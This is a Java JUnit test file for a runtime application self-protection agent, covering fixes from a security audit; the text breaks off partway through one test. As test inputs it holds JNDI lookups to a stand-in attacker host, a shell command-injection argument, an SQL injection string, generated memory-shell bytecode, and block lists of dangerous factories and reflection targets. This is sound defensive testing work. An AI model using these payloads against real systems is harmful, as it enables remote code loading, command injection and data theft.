package io.xdr.rasp;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import bsh.BshTestEvaluator;
import io.xdr.rasp.agent.RaspPremain;
import io.xdr.rasp.bridge.RaspRuntimeClient;
import io.xdr.rasp.bridge.RaspSecurityException;
import io.xdr.rasp.bridge.TlvCodec;
import io.xdr.rasp.bridge.Verdict;
import io.xdr.rasp.context.ContextHolder;
import io.xdr.rasp.context.RequestScope;
import io.xdr.rasp.detectors.DeserializationDetector;
import io.xdr.rasp.detectors.ExpressionDetector;
import io.xdr.rasp.detectors.JndiDetector;
import io.xdr.rasp.detectors.MemshellTransformer;
import io.xdr.rasp.sinks.CommandInterceptor;
import io.xdr.rasp.sinks.SqlInterceptor;
import io.xdr.rasp.sinks.SsrfSocketInterceptor;
import io.xdr.rasp.spy.SpyDispatcher;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.io.Serializable;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.URL;
import java.security.ProtectionDomain;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Comparator;
import java.util.List;
import java.util.Map;
import java.util.PriorityQueue;
import java.util.Set;
import java.util.concurrent.Callable;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.concurrent.atomic.AtomicReference;
import javax.management.BadAttributeValueExpException;
import javax.naming.Reference;
import org.apache.groovy.GroovyTestEvaluator;
import org.codehaus.groovy.CodehausGroovyTestEvaluator;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.objectweb.asm.ClassReader;
import org.objectweb.asm.ClassVisitor;
import org.objectweb.asm.ClassWriter;
import org.objectweb.asm.Label;
import org.objectweb.asm.MethodVisitor;
import org.objectweb.asm.Opcodes;
import org.springframework.expression.spel.standard.SpelTestEvaluator;
import org.thymeleaf.ThymeleafTestEvaluator;

/**
 * Targeted regression suite covering independent adversarial audit {@code R-L3} findings
 * ({@code C-01}, {@code C-08}, {@code H-08}, {@code H-10}, {@code H-11}, {@code M-06},
 * {@code L-03}) in {@code planes/app/rasp-java}.
 */
@SuppressWarnings("try")
public final class RaspAuditRemediationTest {

    private static final String TEST_TRACE_ID = "4bf92f3577b34da6a3ce929d0e0e4736";
    private static final String TEST_SPAN_ID = "00f067aa0ba902b7";
    private static final String TEST_TRACEPARENT =
            "00-" + TEST_TRACE_ID + "-" + TEST_SPAN_ID + "-01";

    private static final ThreadLocal<DeserializationDetector> DEEP_PQ_DETECTOR =
            new ThreadLocal<>();

    public static final AtomicBoolean LAZY_GADGET_CLINIT_RAN = new AtomicBoolean(false);

    @AfterEach
    void cleanup() {
        ContextHolder.clear();
        SpyDispatcher.unregister();
        DEEP_PQ_DETECTOR.remove();
        LAZY_GADGET_CLINIT_RAN.set(false);
    }

    // =========================================================================
    // C-01: ReentrantReadWriteLock JNI UAF Stress Test (32 Virtual Threads + close())
    // =========================================================================

    @Test
    void c01_concurrentVirtualThreadsEvalTlvDuringCloseHasNoUaf() throws Exception {
        final int virtualThreadCount = 32;
        final int rounds = 5;

        RequestScope scope =
                RequestScope.builder()
                        .requestId("req-c01")
                        .traceparent(TEST_TRACEPARENT)
                        .method("GET")
                        .route("/api/items")
                        .build();
        byte[] tlvFrame =
                TlvCodec.encodeSqlSink(
                        scope, TlvCodec.SqlDialect.POSTGRES, "SELECT id FROM items WHERE id = ?", true);

        for (int round = 0; round < rounds; round++) {
            RaspRuntimeClient client = RaspRuntimeClient.createDefault();
            CountDownLatch ready = new CountDownLatch(virtualThreadCount);
            CountDownLatch go = new CountDownLatch(1);
            AtomicReference<Throwable> failure = new AtomicReference<>();
            AtomicInteger virtualCount = new AtomicInteger();
            AtomicInteger completedCalls = new AtomicInteger();

            List<Thread> workers = new ArrayList<>(virtualThreadCount);
            for (int i = 0; i < virtualThreadCount; i++) {
                final int workerId = i;
                Thread t =
                        startVirtualOrPlatformThread(
                                () -> {
                                    if (isVirtualThread(Thread.currentThread())) {
                                        virtualCount.incrementAndGet();
                                    }
                                    ready.countDown();
                                    try {
                                        assertTrue(go.await(5, TimeUnit.SECONDS));
                                        for (int iter = 0; iter < 400; iter++) {
                                            Verdict v = client.evalTlv(tlvFrame);
                                            assertNotNull(v);
                                            if ((iter & 63) == 0 && (workerId & 3) == 0) {
                                                assertNotNull(client.healthJson());
                                                assertNotNull(client.popEventsJsonl(4));
                                            }
                                            completedCalls.incrementAndGet();
                                        }
                                    } catch (Throwable ex) {
                                        failure.compareAndSet(null, ex);
                                    }
                                });
                workers.add(t);
            }

            assertTrue(ready.await(5, TimeUnit.SECONDS));
            Thread closer =
                    startVirtualOrPlatformThread(
                            () -> {
                                try {
                                    assertTrue(go.await(5, TimeUnit.SECONDS));
                                    Thread.sleep(1);
                                    client.close();
                                    // Idempotent second close must be a safe no-op.
                                    client.close();
                                } catch (Throwable ex) {
                                    failure.compareAndSet(null, ex);
                                }
                            });

            go.countDown();
            closer.join(10_000);
            for (Thread worker : workers) {
                worker.join(10_000);
            }

            assertNull(failure.get(), () -> "Unexpected concurrent error: " + failure.get());
            assertFalse(client.isOpen());
            assertTrue(completedCalls.get() > 0);
            if (Runtime.version().feature() >= 21) {
                assertEquals(virtualThreadCount, virtualCount.get());
            }

            // Post-close operations must safely fail-open/return closed defaults without JNI UAF.
            assertEquals(Verdict.Action.ALLOW, client.evalTlv(tlvFrame).action());
            assertEquals(-1, client.applyPolicyDsse("{}", null));
            assertEquals(-1, client.setWorkloadIsolation(true));
            assertNull(client.stageClassDump("com/evil/Closed", new byte[] {1, 2, 3, 4}));
            assertEquals("", client.popEventsJsonl(16));
            assertEquals("{}", client.healthJson());
        }
    }

    // =========================================================================
    // C-08: Class-Name Bypass ($$Lambda / Spoofed Prefix) & Borrowed ProtectionDomain
    // =========================================================================

    @Test
    void c08_userLoadedLambdaNamedMemshellAndBorrowedProtectionDomainBlocked() {
        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            MemshellTransformer transformer = new MemshellTransformer(client);
            InMemoryTestClassLoader userLoader =
                    new InMemoryTestClassLoader(getClass().getClassLoader(), Collections.emptySet());

            RequestScope scope =
                    RequestScope.builder()
                            .requestId("req-c08")
                            .traceparent(TEST_TRACEPARENT)
                            .method("POST")
                            .route("/api/upload")
                            .build();

            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(scope)) {
                // 1. User-loaded class named `com/evil/Shell$$Lambda$1` MUST NOT be skipped!
                byte[] lambdaNamedShell =
                        generateCodelessFilterMemshell("com/evil/Shell$$Lambda$1", 0);
                RaspSecurityException lambdaEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        transformer.transform(
                                                userLoader,
                                                "com/evil/Shell$$Lambda$1",
                                                null,
                                                null,
                                                lambdaNamedShell));
                assertEquals("jvm.memshell.bytecode", lambdaEx.getRuleId());
                assertEquals(64, lambdaEx.getDumpId().length());

                // 2. Even with rawClassName == null and ACC_SYNTHETIC set, non-LambdaMetafactory
                //    caller MUST NOT bypass detection.
                byte[] syntheticHiddenSpoof =
                        generateCodelessFilterMemshell(
                                "com/evil/Hidden$$Lambda$42", Opcodes.ACC_SYNTHETIC);
                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                transformer.transform(
                                        userLoader, null, null, null, syntheticHiddenSpoof));

                // 3. Spoofed internal prefix (`io/xdr/rasp/` or `jdk/proxy9/`) on an untrusted
                //    user ClassLoader MUST NOT be exempted.
                byte[] spoofedAgentShell =
                        generateCodelessFilterMemshell("io/xdr/rasp/SpoofedMemshell", 0);
                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                transformer.transform(
                                        userLoader,
                                        "io/xdr/rasp/SpoofedMemshell",
                                        null,
                                        null,
                                        spoofedAgentShell));

                byte[] spoofedProxyShell =
                        generateCodelessFilterMemshell("jdk/proxy9/SpoofedProxyShell", 0);
                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                transformer.transform(
                                        userLoader,
                                        "jdk/proxy9/SpoofedProxyShell",
                                        null,
                                        null,
                                        spoofedProxyShell));

                // 4. Borrowed ProtectionDomain (valid on-disk CodeSource location, but NO `.class`
                //    resource in loader) MUST still be treated as codeless and BLOCKED!
                ProtectionDomain borrowedPd = RaspAuditRemediationTest.class.getProtectionDomain();
                assertFalse(
                        MemshellTransformer.isCodeless(borrowedPd),
                        "Borrowed ProtectionDomain intentionally has a real CodeSource location");
                assertTrue(
                        MemshellTransformer.isCodeless(
                                userLoader, "com/evil/BorrowedPdShell", null, borrowedPd),
                        "In-memory class with no `.class` resource must be marked codeless");

                byte[] borrowedPdShell =
                        generateCodelessFilterMemshell("com/evil/BorrowedPdShell", 0);
                RaspSecurityException borrowedEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        transformer.transform(
                                                userLoader,
                                                "com/evil/BorrowedPdShell",
                                                null,
                                                borrowedPd,
                                                borrowedPdShell));
                assertEquals("jvm.memshell.bytecode", borrowedEx.getRuleId());
                assertEquals(64, borrowedEx.getDumpId().length());

                // 5. Legitimate class backed by real `.class` resource + ProtectionDomain is NOT codeless.
                assertFalse(
                        MemshellTransformer.isCodeless(
                                RaspAuditRemediationTest.class.getClassLoader(),
                                "io/xdr/rasp/RaspAuditRemediationTest",
                                null,
                                borrowedPd));
            }
        }
    }

    // =========================================================================
    // H-08: Expanded JNDI Local Factories/Beans + Schemeless corbaname:/iiopname:
    // =========================================================================

    @Test
    void h08_jndiExpandedLocalFactoriesBeansAndSchemelessCorbaIiopBlocked() {
        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            JndiDetector jndi = new JndiDetector(client);

            // Benign local ENC lookup remains allowed.
            assertEquals(
                    Verdict.Action.ALLOW,
                    jndi.checkLookup("java:comp/env/jdbc/OrdersDS").action());

            // 1. MemoryUserDatabaseFactory moved to DANGEROUS_LOCAL_FACTORIES blocks as factoryClassName.
            Reference memUserDbRef =
                    new Reference(
                            "org.apache.catalina.UserDatabase",
                            "org.apache.catalina.users.MemoryUserDatabaseFactory",
                            null);
            RaspSecurityException memDbEx =
                    assertThrows(
                            RaspSecurityException.class,
                            () -> jndi.checkReference("java:comp/env/userdb", memUserDbRef));
            assertEquals("jvm.jndi.local_factory", memDbEx.getRuleId());

            // 2. MailSessionFactory, SendMailFactory, and H2 JdbcDataSourceFactory blocked as factories.
            for (String factory :
                    List.of(
                            "org.apache.naming.factory.MailSessionFactory",
                            "org.apache.naming.factory.SendMailFactory",
                            "org.h2.jdbcx.JdbcDataSourceFactory")) {
                Reference ref = new Reference("javax.sql.DataSource", factory, null);
                RaspSecurityException ex =
                        assertThrows(
                                RaspSecurityException.class,
                                () -> jndi.checkReference("java:comp/env/res", ref),
                                "Expected block for factory " + factory);
                assertEquals("jvm.jndi.local_factory", ex.getRuleId());
            }

            // 3. Spring MethodInvokingFactoryBean blocked as target bean.
            Reference methodInvokingRef =
                    new Reference(
                            "org.springframework.beans.factory.config.MethodInvokingFactoryBean",
                            "org.apache.naming.factory.ResourceFactory",
                            null);
            assertThrows(
                    RaspSecurityException.class,
                    () -> jndi.checkReference("java:comp/env/springBean", methodInvokingRef));

            assertThrows(
                    RaspSecurityException.class,
                    () ->
                            jndi.checkLookup(
                                    "java:comp/env/springBean",
                                    "",
                                    "org.springframework.beans.factory.config.MethodInvokingFactoryBean",
                                    Collections.emptyMap()));

            // 4. corbaname: and iiopname: WITHOUT `//` blocked in both 1-arg and 4-arg checkLookup
            // (caught by either the Rust engine `deser.jndi_injection` or Java fallback `jvm.jndi.dangerous_scheme`).
            RaspSecurityException corbaEx =
                    assertThrows(
                            RaspSecurityException.class,
                            () -> jndi.checkLookup("corbaname:iiop:attacker.invalid:1050#Exploit"));
            assertTrue(
                    "deser.jndi_injection".equals(corbaEx.getRuleId())
                            || "jvm.jndi.dangerous_scheme".equals(corbaEx.getRuleId()),
                    "unexpected ruleId: " + corbaEx.getRuleId());

            RaspSecurityException corbaUpperEx =
                    assertThrows(
                            RaspSecurityException.class,
                            () -> jndi.checkLookup("CORBANAME:rir:#Exploit"));
            assertTrue(
                    "deser.jndi_injection".equals(corbaUpperEx.getRuleId())
                            || "jvm.jndi.dangerous_scheme".equals(corbaUpperEx.getRuleId()),
                    "unexpected ruleId: " + corbaUpperEx.getRuleId());

            RaspSecurityException iiopEx =
                    assertThrows(
                            RaspSecurityException.class,
                            () -> jndi.checkLookup("iiopname:attacker.invalid:1050/Exploit"));
            assertTrue(
                    "deser.jndi_injection".equals(iiopEx.getRuleId())
                            || "jvm.jndi.dangerous_scheme".equals(iiopEx.getRuleId()),
                    "unexpected ruleId: " + iiopEx.getRuleId());

            assertThrows(
                    RaspSecurityException.class,
                    () ->
                            jndi.checkLookup(
                                    "corbaname:iiop:attacker.invalid:1050#Exploit",
                                    "",
                                    "",
                                    Collections.emptyMap()));
        }
    }

    // =========================================================================
    // H-10: Default ASM Hook Profiles + AgentSpyListener.onMethodEntry End-to-End Block
    // =========================================================================

    @Test
    void h10_defaultAsmHookProfilesWeaveAndDispatchThroughAgentSpyListenerToBlock()
            throws Exception {
        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            SpyDispatcher.register(RaspPremain.createSpyListener(client));
            MemshellTransformer transformer = new MemshellTransformer(client);

            // Verify all required JDK/container hook profiles are enabled by default.
            Map<String, Set<String>> profiles = transformer.hookProfiles();
            assertEquals(Set.of("start"), profiles.get("java/lang/ProcessBuilder"));
            assertEquals(
                    Set.of("resolveClass", "resolveProxyClass"),
                    profiles.get("java/io/ObjectInputStream"));
            assertEquals(Set.of("lookup"), profiles.get("javax/naming/InitialContext"));
            assertEquals(
                    Set.of("addFilter", "addServlet"),
                    profiles.get("jakarta/servlet/ServletContext"));
            assertEquals(
                    Set.of("addFilter", "addServlet"),
                    profiles.get("javax/servlet/ServletContext"));
            assertEquals(
                    Set.of("registerMapping"),
                    profiles.get(
                            "org/springframework/web/servlet/handler/AbstractHandlerMethodMapping"));

            ProtectionDomain backedPd = RaspAuditRemediationTest.class.getProtectionDomain();
            InMemoryTestClassLoader backedLoader =
                    new InMemoryTestClassLoader(
                            getClass().getClassLoader(),
                            Set.of(
                                    "org/springframework/web/servlet/handler/AbstractHandlerMethodMapping",
                                    "jakarta/servlet/ServletContext",
                                    "com/corp/TestServletContextImpl",
                                    "com/corp/TestInitialContextImpl",
                                    "com/corp/TestObjectInputStreamImpl"));

            // 1. Real ASM-transformed Spring AbstractHandlerMethodMapping#registerMapping (with
            //    conditional branch + StackMapTable) weaves entry hook, allows boot, blocks mid-request.
            byte[] springRaw = generateSpringMappingClassWithBranch();
            byte[] springWoven =
                    transformer.transform(
                            backedLoader,
                            "org/springframework/web/servlet/handler/AbstractHandlerMethodMapping",
                            null,
                            backedPd,
                            springRaw);
            assertNotNull(springWoven, "Expected default hook profile to instrument AbstractHandlerMethodMapping");

            Class<?> springCls =
                    backedLoader.define(
                            "org.springframework.web.servlet.handler.AbstractHandlerMethodMapping",
                            springWoven);
            Object springInst = springCls.getDeclaredConstructor().newInstance();
            Method registerMapping =
                    springCls.getMethod(
                            "registerMapping", Object.class, Object.class, Method.class);

            // Container startup (outside RequestScope) is allowed.
            assertEquals(
                    "registered:GET /health",
                    registerMapping.invoke(springInst, "GET /health", "HealthController", null));

            // Mid-request dynamic mapping registration is blocked by AgentSpyListener!
            RequestScope reqScope =
                    RequestScope.builder()
                            .requestId("req-h10")
                            .traceparent(TEST_TRACEPARENT)
                            .method("POST")
                            .route("/api/eval")
                            .addParam("report.pdf; id")
                            .build();
            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(reqScope)) {
                InvocationTargetException springIte =
                        assertThrows(
                                InvocationTargetException.class,
                                () ->
                                        registerMapping.invoke(
                                                springInst, "GET /pwn", "EvilShell", null));
                assertTrue(springIte.getCause() instanceof RaspSecurityException);
                assertEquals(
                        "jvm.memshell.runtime_reg",
                        ((RaspSecurityException) springIte.getCause()).getRuleId());
            }

            // 2. Real ASM-transformed jakarta/servlet/ServletContext implementation (#addFilter & #addServlet).
            byte[] servletIfaceRaw = generateJakartaServletContextInterface();
            backedLoader.define("jakarta.servlet.ServletContext", servletIfaceRaw);

            byte[] servletImplRaw = generateJakartaServletContextImpl();
            byte[] servletImplWoven =
                    transformer.transform(
                            backedLoader,
                            "com/corp/TestServletContextImpl",
                            null,
                            backedPd,
                            servletImplRaw);
            assertNotNull(servletImplWoven, "Expected ServletContext impl to be instrumented");

            Class<?> servletImplCls =
                    backedLoader.define("com.corp.TestServletContextImpl", servletImplWoven);
            Object servletImpl = servletImplCls.getDeclaredConstructor().newInstance();
            Method addFilter = servletImplCls.getMethod("addFilter", String.class, String.class);
            Method addServlet = servletImplCls.getMethod("addServlet", String.class, String.class);

            // Startup outside request is allowed.
            assertEquals("filter:audit", addFilter.invoke(servletImpl, "audit", "com.corp.AuditFilter"));
            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(reqScope)) {
                InvocationTargetException filterIte =
                        assertThrows(
                                InvocationTargetException.class,
                                () -> addFilter.invoke(servletImpl, "evilFilter", "com.evil.Shell"));
                assertTrue(filterIte.getCause() instanceof RaspSecurityException);
                assertEquals(
                        "jvm.memshell.runtime_reg",
                        ((RaspSecurityException) filterIte.getCause()).getRuleId());

                InvocationTargetException servletIte =
                        assertThrows(
                                InvocationTargetException.class,
                                () -> addServlet.invoke(servletImpl, "evilServlet", "com.evil.Shell"));
                assertTrue(servletIte.getCause() instanceof RaspSecurityException);
                assertEquals(
                        "jvm.memshell.runtime_reg",
                        ((RaspSecurityException) servletIte.getCause()).getRuleId());
            }

            // 3. Real ASM-transformed javax/naming/InitialContext subclass (#lookup).
            byte[] jndiRaw = generateInitialContextSubclass();
            byte[] jndiWoven =
                    transformer.transform(
                            backedLoader,
                            "com/corp/TestInitialContextImpl",
                            null,
                            backedPd,
                            jndiRaw);
            assertNotNull(jndiWoven, "Expected InitialContext subclass to be instrumented");

            Class<?> jndiCls = backedLoader.define("com.corp.TestInitialContextImpl", jndiWoven);
            Object jndiInst = jndiCls.getDeclaredConstructor().newInstance();
            Method lookupMethod = jndiCls.getMethod("lookup", String.class);
            assertEquals(
                    "resolved:java:comp/env/jdbc/OrdersDS",
                    lookupMethod.invoke(jndiInst, "java:comp/env/jdbc/OrdersDS"));

            InvocationTargetException ldapIte =
                    assertThrows(
                            InvocationTargetException.class,
                            () ->
                                    lookupMethod.invoke(
                                            jndiInst, "ldap://attacker.invalid:1389/Exploit"));
            assertTrue(ldapIte.getCause() instanceof RaspSecurityException);

            InvocationTargetException corbaIte =
                    assertThrows(
                            InvocationTargetException.class,
                            () ->
                                    lookupMethod.invoke(
                                            jndiInst, "corbaname:iiop:attacker.invalid:1050#Exploit"));
            assertTrue(corbaIte.getCause() instanceof RaspSecurityException);

            // 4. Real ASM-transformed java/io/ObjectInputStream subclass (#resolveClass).
            byte[] oisRaw = generateObjectInputStreamSubclass();
            byte[] oisWoven =
                    transformer.transform(
                            backedLoader,
                            "com/corp/TestObjectInputStreamImpl",
                            null,
                            backedPd,
                            oisRaw);
            assertNotNull(oisWoven, "Expected ObjectInputStream subclass to be instrumented");

            Class<?> oisCls = backedLoader.define("com.corp.TestObjectInputStreamImpl", oisWoven);
            byte[] serializedGadget = serialize(new BadAttributeValueExpException("probe"));
            Object oisInst =
                    oisCls.getDeclaredConstructor(InputStream.class)
                            .newInstance(new ByteArrayInputStream(serializedGadget));
            try (ObjectInputStream ois = (ObjectInputStream) oisInst) {
                RaspSecurityException deserEx =
                        assertThrows(RaspSecurityException.class, ois::readObject);
                assertEquals("deser.gadget_chain", deserEx.getRuleId());
            }

            // 5. Real JDK java/lang/ProcessBuilder.class bytecode transforms cleanly via default
            //    hook profile and AgentSpyListener blocks tainted ProcessBuilder#start!
            try (InputStream pbStream =
                    ClassLoader.getSystemResourceAsStream("java/lang/ProcessBuilder.class")) {
                assertNotNull(pbStream);
                byte[] pbOriginal = pbStream.readAllBytes();
                byte[] pbWoven =
                        transformer.transform(
                                null, "java/lang/ProcessBuilder", ProcessBuilder.class, null, pbOriginal);
                assertNotNull(pbWoven, "Expected ProcessBuilder to be instrumented by default profile");
                assertTrue(
                        methodContainsSpyOnMethodEntry(pbWoven, "start"),
                        "Expected woven INVOKESTATIC SpyDispatcher.onMethodEntry inside ProcessBuilder#start");
            }

            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(reqScope)) {
                ProcessBuilder evilPb = new ProcessBuilder("sh", "-c", "cat report.pdf; id");
                RaspSecurityException cmdEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        SpyDispatcher.onMethodEntry(
                                                "java/lang/ProcessBuilder",
                                                "start",
                                                "()Ljava/lang/Process;",
                                                new Object[] {evilPb}));
                assertTrue(cmdEx.getRuleId().startsWith("cmd."), cmdEx.getRuleId());
            }

            // 6. Custom instrumentClassPrefixes + multi-primitive argument boxing (boolean/int/long/double/String)
            //    verifies cleanly on OpenJDK 23 bytecode verifier.
            MemshellTransformer prefixTransformer =
                    new MemshellTransformer(client, Set.of("com/corp/custom/"));
            InMemoryTestClassLoader customLoader =
                    new InMemoryTestClassLoader(
                            getClass().getClassLoader(), Set.of("com/corp/custom/PrimitiveService"));
            byte[] primRaw = generatePrimitiveArgServiceClass();
            byte[] primWoven =
                    prefixTransformer.transform(
                            customLoader,
                            "com/corp/custom/PrimitiveService",
                            null,
                            backedPd,
                            primRaw);
            assertNotNull(primWoven);

            AtomicReference<Object[]> capturedArgs = new AtomicReference<>();
            SpyDispatcher.register(
                    new io.xdr.rasp.spy.SpyListener() {
                        @Override
                        public void onMethodEntry(
                                String ownerInternalName,
                                String methodName,
                                String descriptor,
                                Object[] args) {
                            capturedArgs.set(args);
                        }
                    });
            Class<?> primCls =
                    customLoader.define("com.corp.custom.PrimitiveService", primWoven);
            Object primInst = primCls.getDeclaredConstructor().newInstance();
            Method compute =
                    primCls.getMethod(
                            "compute", boolean.class, int.class, long.class, double.class, String.class);
            assertEquals("ok", compute.invoke(primInst, true, 7, 99L, 3.5d, "ok"));
            Object[] observed = capturedArgs.get();
            assertNotNull(observed);
            assertEquals(6, observed.length);
            assertEquals(primInst, observed[0]);
            assertEquals(Boolean.TRUE, observed[1]);
            assertEquals(7, observed[2]);
            assertEquals(99L, observed[3]);
            assertEquals(3.5d, observed[4]);
            assertEquals("ok", observed[5]);
        }
    }

    // =========================================================================
    // H-11: Plain ThreadLocal Isolation, Decoupled Param Budget, 256-Frame Walk,
    //       and Filtered ExpressionDetector Reflection + Expanded Engine Prefixes
    // =========================================================================

    @Test
    void h11_contextIsolationDecoupledParamBudgetDeepStackScanAndFilteredExpressionReflection()
            throws Exception {
        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            // --- H-11.1: Plain ThreadLocal does NOT leak to child/pool threads created mid-request ---
            RequestScope parentScope =
                    RequestScope.builder()
                            .requestId("req-parent")
                            .traceparent(TEST_TRACEPARENT)
                            .method("POST")
                            .route("/api/checkout")
                            .build();

            AtomicReference<RequestScope> rawChildObserved = new AtomicReference<>(parentScope);
            AtomicReference<RequestScope> rawVirtualObserved = new AtomicReference<>(parentScope);
            AtomicReference<String> wrappedCallableTrace = new AtomicReference<>();

            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(parentScope)) {
                Thread rawChild =
                        new Thread(
                                () -> rawChildObserved.set(ContextHolder.current()),
                                "xdr-unwrapped-pool-worker");
                rawChild.start();
                rawChild.join(5_000);

                Thread rawVirtual =
                        startVirtualOrPlatformThread(
                                () -> rawVirtualObserved.set(ContextHolder.current()));
                rawVirtual.join(5_000);

                Callable<String> wrappedCallable =
                        ContextHolder.wrap(
                                () -> {
                                    RequestScope cur = ContextHolder.current();
                                    return cur == null ? null : cur.traceId();
                                });
                Thread wrappedWorker =
                        startVirtualOrPlatformThread(
                                () -> {
                                    try {
                                        wrappedCallableTrace.set(wrappedCallable.call());
                                    } catch (Exception e) {
                                        throw new RuntimeException(e);
                                    }
                                });
                wrappedWorker.join(5_000);
            }

            assertNull(
                    rawChildObserved.get(),
                    "Unwrapped child platform thread MUST NOT inherit request scope");
            assertNull(
                    rawVirtualObserved.get(),
                    "Unwrapped child virtual thread MUST NOT inherit request scope");
            assertEquals(TEST_TRACE_ID, wrappedCallableTrace.get());

            // --- H-11.2: Decoupled param taint storage (64 params / 16 KiB) survives >1 KiB metadata ---
            String sqliPayload = "' OR 1=1 --";
            RequestScope.Builder bloatedBuilder =
                    RequestScope.builder()
                            .requestId("req-bloated-meta-1234567890")
                            .traceparent(TEST_TRACEPARENT)
                            .clientIp("198.51.100.77")
                            .method("POST")
                            .path("/api/v1/catalog/search/" + "a".repeat(220))
                            .route("/api/v1/catalog/search/" + "b".repeat(150))
                            .query("filter=" + "c".repeat(150))
                            .userId("user-" + "u".repeat(60));
            for (int i = 0; i < 12; i++) {
                bloatedBuilder.addHeader("X-Benign-Header-" + i, "v".repeat(100));
            }
            bloatedBuilder.addParam(sqliPayload);
            RequestScope bloatedScope = bloatedBuilder.build();

            assertTrue(
                    bloatedScope.estimatedBytes() < RequestScope.MAX_SCOPE_BYTES,
                    "Metadata must stay < 1 KiB, got " + bloatedScope.estimatedBytes());
            assertTrue(
                    bloatedScope.estimatedBytes() >= 900,
                    "Expected metadata budget nearly saturated, got "
                            + bloatedScope.estimatedBytes());
            assertTrue(
                    bloatedScope.paramValues().contains(sqliPayload),
                    "Malicious param must NOT be evicted by benign path/headers");

            SqlInterceptor sql = new SqlInterceptor(client);
            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(bloatedScope)) {
                RaspSecurityException sqliEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        sql.checkStatement(
                                                "jdbc:mysql://db.internal:3306/app",
                                                "SELECT * FROM users WHERE name = '"
                                                        + sqliPayload
                                                        + "'"));
                assertTrue(sqliEx.getRuleId().startsWith("sql."), sqliEx.getRuleId());
            }

            // Param taint budget itself stays strictly bounded to 64 params / 16 KiB.
            RequestScope.Builder manyParamsBuilder = RequestScope.builder().requestId("req-cap");
            for (int i = 0; i < 100; i++) {
                manyParamsBuilder.addParam("p-" + i + "-" + "Z".repeat(400));
            }
            RequestScope manyParamsScope = manyParamsBuilder.build();
            assertTrue(manyParamsScope.paramValues().size() <= RequestScope.MAX_PARAM_COUNT);
            assertTrue(manyParamsScope.estimatedParamBytes() <= RequestScope.MAX_PARAM_BYTES);
            assertTrue(manyParamsScope.paramValues().size() >= 32);

            // --- H-11.3: StackWalker 256-frame scan depth (while telemetry stays top 24 frames) ---
            ExpressionDetector expr = new ExpressionDetector(client);
            RequestScope exprScope =
                    RequestScope.builder()
                            .requestId("req-expr-deep")
                            .traceparent(TEST_TRACEPARENT)
                            .method("POST")
                            .route("/api/template")
                            .build();
            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(exprScope)) {
                // Drain prior events before deep stack check.
                client.popEventsJsonl(64);

                // Depth 90 exceeds old 64-frame limit, still caught within 256-frame limit!
                RaspSecurityException deepSpelEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        SpelTestEvaluator.evaluateReflectiveCallAtDepth(
                                                expr, "java.lang.Runtime", "exec", 90));
                assertEquals("jvm.expr.stack_correlation", deepSpelEx.getRuleId());

                // Verify telemetry stack_frames capture remains bounded to top 24 frames.
                String deepEventJsonl = client.popEventsJsonl(16);
                assertTrue(deepEventJsonl.contains("jvm.expr.stack_correlation"), deepEventJsonl);
                assertTrue(
                        countOccurrences(deepEventJsonl, "bounceReflection") <= 24,
                        "Telemetry capture must remain capped at top 24 frames");

                // DeserializationDetector PriorityQueue check > 48 frames deep (depth 70).
                DeserializationDetector deser = new DeserializationDetector(client);
                PriorityQueue<String> pq = new PriorityQueue<>(new DeepStackTestComparator());
                pq.add("b");
                pq.add("a");
                byte[] pqBytes = serialize(pq);
                DEEP_PQ_DETECTOR.set(deser);
                try (ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(pqBytes))) {
                    RaspSecurityException deepPqEx =
                            assertThrows(RaspSecurityException.class, ois::readObject);
                    assertTrue(
                            "jvm.deser.pq_comparator".equals(deepPqEx.getRuleId())
                                    || "deser.gadget_chain".equals(deepPqEx.getRuleId()),
                            deepPqEx.getRuleId());
                } finally {
                    DEEP_PQ_DETECTOR.remove();
                }

                // --- H-11.4: ExpressionDetector reflection target filter + new engine prefixes ---
                // Benign SpEL bean getter reflection MUST NOT be falsely blocked!
                assertEquals(
                        Verdict.Action.ALLOW,
                        SpelTestEvaluator.evaluateReflectiveCall(
                                        expr, "com.corp.OrderDto", "getOrderId")
                                .action());
                assertEquals(
                        Verdict.Action.ALLOW,
                        SpelTestEvaluator.evaluateReflectiveCall(expr, "java.lang.String", "length")
                                .action());

                // All high-risk target classes MUST be blocked under expression engine frames.
                for (String highRiskClass :
                        List.of(
                                "java.lang.Runtime",
                                "java.lang.ProcessBuilder",
                                "java.lang.ClassLoader",
                                "javax.script.ScriptEngineManager",
                                "javax.naming.InitialContext",
                                "sun.misc.Unsafe",
                                "java.lang.System",
                                "java.net.URLClassLoader",
                                "java.lang.reflect.Method")) {
                    RaspSecurityException ex =
                            assertThrows(
